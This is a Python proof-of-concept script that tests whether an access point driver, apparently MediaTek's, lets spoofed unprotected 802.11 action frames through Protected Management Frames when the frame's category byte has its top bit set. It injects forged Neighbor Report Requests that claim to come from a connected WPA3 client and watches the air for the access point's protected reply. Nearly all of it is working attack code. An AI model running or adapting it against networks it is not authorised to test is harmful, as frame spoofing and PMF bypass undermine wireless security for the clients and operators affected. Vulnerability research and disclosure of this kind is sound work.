#!/usr/bin/env python3
"""An action frame whose category has the top bit set is exempt from Protected Management Frames (802.11w).

No passphrase. --victim is the address of a client that is connected to the access point with PMF (any WPA3 client).
Per round, two unprotected Neighbor Report Requests are sent with Address 2 = victim:
  control  category 0x05 (Radio Measurement), action 4, SSID element = the network's own SSID
  test     category 0x85, same body
Both are well-formed and short. A correct access point drops both, because a PMF client's radio-measurement frames must
be protected. The affected driver drops the control and answers the test: it transmits a protected action frame (a
Neighbor Report Response) to the victim a few milliseconds later. That reply, read from the air, is the result.
The victim ignores the unsolicited reply and stays connected. Needs neighbour reports enabled on the access point
(MediaTek default `RRMEnable=1`).
"""
import time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def replies(air, v, window=0.5):
    """Protected action frames from the access point to the victim within `window` seconds (retransmissions not counted)."""
    if air.dry: return 0
    n, end = 0, time.time() + window
    while time.time() < end:
        f, _ = air.wait(air.to(v, lambda p: True if p[0] == 0xd0 and p[1] & 0x40 and not p[1] & 0x08 else None), end - time.time())
        if f: n += 1
    return n


def main():
    p = A.base_parser(__doc__)
    p.add_argument('--victim', required=True); p.add_argument('--rounds', type=int, default=3)
    a = p.parse_args()
    air = A.Air(a); v = d.mac(a.victim); ssid = a.ssid.encode(); air.listen()
    if len(ssid) > 32: raise SystemExit('SSID longer than 32 bytes')
    base = 0 if air.dry else replies(air, v, 3.0)
    A.say('baseline: %d protected action frame(s) from the access point to the victim in 3 s' % base)
    got = {0x05: 0, 0x85: 0}
    for r in range(a.rounds):
        for cat in (0x05, 0x85):
            body = bytes([4, 0x40 + r, 0, len(ssid)]) + ssid                         # action 4, dialog token, SSID element
            air.send(d.action(air.bssid, v, cat, body, seq=0x700 + 2 * r + (cat >> 7)), 'neighbor report request, category %#04x' % cat)
            n = replies(air, v); got[cat] += 1 if n else 0
            A.say('round %d  category %#04x  %s' % (r + 1, cat, 'access point replied to the victim (%d frame(s))' % n if n else 'no reply'))
            time.sleep(1.0)
    if air.dry: air.close(); return
    if got[0x85] and not got[0x05]: res = 'PMF bypassed: the unprotected request with category 0x85 was answered in %d of %d rounds, the control never' % (got[0x85], a.rounds)
    elif got[0x85] and got[0x05]: res = 'inconclusive: replies followed the control as well (is the victim really using PMF? background traffic?)'
    else: res = 'not reproduced: no reply to the test frame (neighbour reports disabled, victim not connected, wrong channel, or not affected)'
    print('RESULT:', res)
    air.close()


if __name__ == '__main__':
    main()
